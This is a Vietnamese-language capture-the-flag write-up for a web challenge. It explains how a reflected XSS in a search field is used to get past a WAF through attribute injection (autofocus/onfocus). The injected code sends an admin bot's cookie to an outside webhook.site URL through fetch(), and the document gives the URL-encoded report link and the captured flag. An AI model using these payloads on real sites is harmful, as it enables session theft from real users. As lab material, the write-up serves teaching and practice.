# 📝 CTF Write-up: Coventry Digital Library

**Thể loại:** Web Security / Client-Side
**Lỗ hổng:** Reflected XSS, WAF Bypass, Bot Exploitation
**Mục tiêu:** Vượt qua WAF, thực thi mã độc XSS để đánh cắp Cookie của Admin Bot.

### 🔍 Bước 1: Thu thập thông tin (Reconnaissance)

Trang web là một hệ thống thư viện kỹ thuật số cho phép tìm kiếm sách. Bài lab cung cấp 3 endpoint chính:

1. `index.php` (hoặc `/`): Trang chủ có chức năng tìm kiếm. Nội dung tìm kiếm được phản hồi (reflect) trực tiếp vào thuộc tính `value` của thẻ `<input>`.
2. `/report.php`: Cho phép gửi URL để Admin Bot kiểm tra. Có filter chặn các URL trỏ ra ngoài internet.
3. `/messages.php`: Hộp thư nội bộ (nhưng có vẻ bot không gửi data tự động vào đây).

**Phân tích điểm tiêm nhiễm (Injection Point):**
Khi tìm kiếm với từ khóa `test`, mã HTML trả về như sau:

```html
<input type="text" name="q" value="test" placeholder="Search by title, author or genre…">

```

### 🛡️ Bước 2: Thử nghiệm và Vượt qua WAF (WAF Bypass)

Hệ thống được trang bị một Web Application Firewall (WAF) khá chặt.

* Khi thử đóng thẻ và mở thẻ mới như `"><script>alert(1)</script>` hoặc `"><svg/onload=alert(1)>`, WAF ngay lập tức trả về lỗi Server Error chặn request.
* Rõ ràng WAF đang dùng Regex để bắt các ký tự nhạy cảm như `<` đi kèm với các thẻ nguy hiểm hoặc event handler.

**Cách giải quyết: Kỹ thuật Attribute Injection**
Thay vì cố gắng thoát khỏi thẻ `<input>` hiện tại (cần dùng `>`), ta có thể tận dụng luôn thẻ này bằng cách chỉ đóng ngoặc kép của thuộc tính `value` và chèn thêm thuộc tính mới.
Payload sử dụng `autofocus` để tự động focus vào ô input, từ đó kích hoạt sự kiện `onfocus`:

```text
" autofocus onfocus="alert(1)

```

Mã HTML sinh ra hợp lệ và không bị WAF phát hiện:

```html
<input type="text" name="q" value="" autofocus onfocus="alert(1)" placeholder="...">

```

Kết quả: Hàm `alert(1)` thực thi thành công. XSS xác nhận!

### 🎣 Bước 3: Chuẩn bị Payload đánh cắp cờ (Exfiltration)

Vì Admin Bot sẽ là người truy cập URL, mục tiêu của ta là lấy `document.cookie` của bot (nơi thường chứa flag).
Do endpoint `/messages.php` không hoạt động như dự kiến, ta chuyển hướng sang dùng **Webhook** (webhook.site) để hứng data từ bên ngoài.

Payload XSS được sửa lại để ngầm gọi lệnh `fetch()`, gửi cookie của Admin ra URL của hacker:

```javascript
" autofocus onfocus="fetch('https://webhook.site/52fce910.../?c='+document.cookie)

```

### 🚀 Bước 4: Bypass URL Filter và Kích hoạt bẫy

Trang `/report.php` yêu cầu URL báo cáo phải bắt đầu bằng `http://web/` hoặc `http://localhost:8080/`. Điều này là do Admin Bot nằm trong mạng nội bộ (Docker) và cần truy cập qua hostname cục bộ thay vì IP Public.

Ta tiến hành **URL-encode** phần payload và ghép với hostname nội bộ:

```text
http://localhost:8080/?q=%22%20autofocus%20onfocus%3D%22fetch(%27https%3A%2F%2Fwebhook.site%2F52fce910-7151-4447-8ba9-38d6f75268dd%2F%3Fc%3D%27%2Bdocument.cookie)

```

Gửi URL này vào form Report cho Admin. Khi Admin (headless browser) truy cập:

1. Trang web load xong.
2. Thuộc tính `autofocus` hoạt động.
3. Kích hoạt sự kiện `onfocus`.
4. Trình duyệt của Bot thực thi lệnh `fetch()`.

### 🚩 Kết quả (Pwned!)

Kiểm tra Webhook, nhận được một HTTP GET request từ Admin Bot. Tham số `c` trên URL chứa toàn bộ nội dung Cookie:

**Flag:** `RAM{4ttr_1nj3ct_w4f_byp4ss_1br4ry}`